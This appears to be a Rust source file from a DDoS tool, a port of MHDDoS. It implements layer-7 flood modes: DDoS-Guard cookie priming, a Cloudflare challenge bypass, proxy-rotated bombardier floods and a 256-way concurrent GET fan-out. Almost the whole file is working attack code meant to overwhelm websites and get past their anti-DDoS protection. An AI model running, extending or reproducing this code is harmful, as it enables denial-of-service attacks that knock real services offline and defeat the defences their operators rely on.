//! BYPASS, DGB, CFB, BOMB, KILLER — only with `challenge-bypass` feature + env acks.

use crate::error::{MhdosError, Result};
use crate::l7::run::payload::pick;
use crate::l7::run::{
    build_one_client, exec_get, exec_get_extra_cookie, pool_max_idle_per_host_for_workers, L7Config,
};
use crate::l7_bypass::run_cfb_helper;
use reqwest::header::{HeaderMap, HeaderName, HeaderValue};
use reqwest::{Client, Url};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::time::sleep;

fn cookie_client_for_worker(cfg: &L7Config, worker_id: usize) -> Result<Client> {
    let idle = pool_max_idle_per_host_for_workers(cfg.workers);
    let proxy = cfg.proxies.as_ref().map(|p| p.get(worker_id));
    build_one_client(
        proxy,
        cfg.insecure_tls,
        cfg.mtls_cert_pem.as_deref(),
        cfg.mtls_key_pem.as_deref(),
        idle,
        true,
    )
    .map_err(MhdosError::from)
}

pub async fn run_bypass_round(
    worker_id: usize,
    work_url: &Url,
    cfg: &L7Config,
    stats: &crate::stats::FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let client = cookie_client_for_worker(cfg, worker_id)?;
    for _ in 0..cfg.rpc {
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            break;
        }
        exec_get(&client, work_url, cfg, stats).await?;
    }
    Ok(())
}

fn dgb_headers_page(ua: &str) -> HeaderMap {
    let mut h = HeaderMap::new();
    let _ = h.insert(
        HeaderName::from_static("user-agent"),
        HeaderValue::from_str(ua).unwrap_or_else(|_| HeaderValue::from_static("mhdos-rs")),
    );
    let _ = h.insert(
        HeaderName::from_static("accept"),
        HeaderValue::from_static("text/html"),
    );
    let _ = h.insert(
        HeaderName::from_static("accept-language"),
        HeaderValue::from_static("en-US"),
    );
    let _ = h.insert(
        HeaderName::from_static("connection"),
        HeaderValue::from_static("keep-alive"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-dest"),
        HeaderValue::from_static("document"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-mode"),
        HeaderValue::from_static("navigate"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-site"),
        HeaderValue::from_static("none"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-user"),
        HeaderValue::from_static("?1"),
    );
    let _ = h.insert(
        HeaderName::from_static("te"),
        HeaderValue::from_static("trailers"),
    );
    let _ = h.insert(
        HeaderName::from_static("dnt"),
        HeaderValue::from_static("1"),
    );
    h
}

fn dgb_headers_script(ua: &str, referer: &str) -> HeaderMap {
    let mut h = HeaderMap::new();
    let _ = h.insert(
        HeaderName::from_static("user-agent"),
        HeaderValue::from_str(ua).unwrap_or_else(|_| HeaderValue::from_static("mhdos-rs")),
    );
    let _ = h.insert(
        HeaderName::from_static("accept"),
        HeaderValue::from_static("*/*"),
    );
    let _ = h.insert(
        HeaderName::from_static("accept-language"),
        HeaderValue::from_static("en-US,en;q=0.5"),
    );
    let _ = h.insert(
        HeaderName::from_static("accept-encoding"),
        HeaderValue::from_static("gzip, deflate"),
    );
    let _ = h.insert(
        HeaderName::from_static("referer"),
        HeaderValue::from_str(referer).unwrap_or_else(|_| HeaderValue::from_static("/")),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-dest"),
        HeaderValue::from_static("script"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-mode"),
        HeaderValue::from_static("no-cors"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-site"),
        HeaderValue::from_static("cross-site"),
    );
    h
}

fn dgb_headers_image(ua: &str, referer: &str) -> HeaderMap {
    let mut h = HeaderMap::new();
    let _ = h.insert(
        HeaderName::from_static("user-agent"),
        HeaderValue::from_str(ua).unwrap_or_else(|_| HeaderValue::from_static("mhdos-rs")),
    );
    let _ = h.insert(
        HeaderName::from_static("accept"),
        HeaderValue::from_static("image/webp,*/*"),
    );
    let _ = h.insert(
        HeaderName::from_static("accept-language"),
        HeaderValue::from_static("en-US,en;q=0.5"),
    );
    let _ = h.insert(
        HeaderName::from_static("accept-encoding"),
        HeaderValue::from_static("gzip, deflate"),
    );
    let _ = h.insert(
        HeaderName::from_static("cache-control"),
        HeaderValue::from_static("no-cache"),
    );
    let _ = h.insert(
        HeaderName::from_static("referer"),
        HeaderValue::from_str(referer).unwrap_or_else(|_| HeaderValue::from_static("/")),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-dest"),
        HeaderValue::from_static("script"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-mode"),
        HeaderValue::from_static("no-cors"),
    );
    let _ = h.insert(
        HeaderName::from_static("sec-fetch-site"),
        HeaderValue::from_static("cross-site"),
    );
    h
}

fn extract_set_cookie_value(headers: &HeaderMap, cookie_name: &str) -> Option<String> {
    for v in headers.get_all(reqwest::header::SET_COOKIE) {
        let s = v.to_str().ok()?;
        if let Some(part) = s.split(';').next() {
            let mut kv = part.splitn(2, '=');
            let k = kv.next()?.trim();
            let val = kv.next()?.trim();
            if k.eq_ignore_ascii_case(cookie_name) {
                return Some(val.to_string());
            }
        }
    }
    None
}

/// DDoS-Guard cookie priming (legacy `dgb_solver`), then a short GET burst.
pub async fn run_dgb_round(
    worker_id: usize,
    work_url: &Url,
    cfg: &L7Config,
    stats: &crate::stats::FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let client = cookie_client_for_worker(cfg, worker_id)?;
    let ua = pick(&cfg.useragents);
    let referer = work_url.as_str();

    let _ = client
        .get(work_url.clone())
        .headers(dgb_headers_page(ua))
        .send()
        .await?;

    let post_res = client
        .post("https://check.ddos-guard.net/check.js")
        .headers(dgb_headers_script(ua, referer))
        .send()
        .await?;

    let headers = post_res.headers().clone();
    let _ = post_res.bytes().await;
    let idss = extract_set_cookie_value(&headers, "__ddg2").ok_or_else(|| {
        MhdosError::BadProxyLine(
            "DGB: no __ddg2 in check.js response (target may not use DDoS-Guard)".to_string(),
        )
    })?;

    let base = work_url.as_str().trim_end_matches('/');
    let wk = format!("{base}/.well-known/ddos-guard/id/{idss}");
    let wk_url = Url::parse(&wk).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?;
    let _ = client
        .get(wk_url)
        .headers(dgb_headers_image(ua, referer))
        .send()
        .await?;

    let n = (cfg.rpc as usize).clamp(1, 5);
    let pause = Duration::from_secs_f64((n as f64 / 100.0).max(0.01));
    for _ in 0..n {
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            break;
        }
        sleep(pause).await;
        exec_get(&client, work_url, cfg, stats).await?;
    }
    Ok(())
}

pub async fn run_cfb_round(
    worker_id: usize,
    work_url: &Url,
    cfg: &L7Config,
    stats: &crate::stats::FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let extra: Option<String> = if let Some(ref helper) = cfg.cfb_helper_path {
        match run_cfb_helper(helper, work_url.as_str()).map_err(MhdosError::BadProxyLine)? {
            Some(s) if !s.is_empty() => Some(s),
            _ => None,
        }
    } else {
        None
    };

    let idle = pool_max_idle_per_host_for_workers(cfg.workers);
    let proxy = cfg.proxies.as_ref().map(|p| p.get(worker_id));
    let cookie_jar = extra.is_none();
    let client = build_one_client(
        proxy,
        cfg.insecure_tls,
        cfg.mtls_cert_pem.as_deref(),
        cfg.mtls_key_pem.as_deref(),
        idle,
        cookie_jar,
    )
    .map_err(MhdosError::from)?;

    for _ in 0..cfg.rpc {
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            break;
        }
        if let Some(ref c) = extra {
            exec_get_extra_cookie(&client, work_url, cfg, stats, Some(c.as_str())).await?;
        } else {
            exec_get(&client, work_url, cfg, stats).await?;
        }
    }
    Ok(())
}

pub async fn run_bomb_round(
    worker_id: usize,
    work_url: &Url,
    cfg: &L7Config,
    stats: &crate::stats::FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let pool = cfg.proxies.as_ref().ok_or(MhdosError::BombRequiresProxy)?;
    let target = work_url.as_str().to_string();
    let path = cfg.bombardier_path.clone();
    let rpc = cfg.rpc.max(1);
    let mut salt = worker_id;
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let proxy_line = pool
            .pick_bombardier_proxy(salt)
            .ok_or(MhdosError::BombRequiresProxy)?
            .to_string();
        salt = salt.wrapping_add(1);
        let path = path.clone();
        let target = target.clone();
        let o = tokio::task::spawn_blocking(move || {
            std::process::Command::new(&path)
                .arg(format!("--connections={}", rpc))
                .arg("--http2")
                .arg("--method=GET")
                .arg("--latencies")
                .arg("--timeout=30s")
                .arg(format!("--requests={}", rpc))
                .arg(format!("--proxy={}", proxy_line))
                .arg(&target)
                .output()
        })
        .await
        .map_err(|e| MhdosError::BadProxyLine(e.to_string()))?
        .map_err(MhdosError::from)?;
        if o.status.success() {
            let n = o.stdout.len() as u64 + o.stderr.len() as u64;
            stats.record_send(n.max(1));
        } else {
            stats.record_error();
        }
        sleep(Duration::from_millis(50)).await;
    }
    Ok(())
}

pub async fn run_killer_round(
    _worker_id: usize,
    client: Arc<Client>,
    work_url: Url,
    cfg: Arc<L7Config>,
    stats: Arc<crate::stats::FloodStats>,
    running: Arc<AtomicBool>,
    deadline: Instant,
) {
    let fan = cfg.killer_fanout.clamp(1, 256);
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let mut handles = Vec::with_capacity(fan);
        for _ in 0..fan {
            let c = client.clone();
            let u = work_url.clone();
            let cfg = cfg.clone();
            let stats = stats.clone();
            handles.push(tokio::spawn(async move {
                let _ = exec_get(&c, &u, &cfg, &stats).await;
            }));
        }
        for h in handles {
            let _ = h.await;
        }
        sleep(Duration::from_millis(5)).await;
    }
}
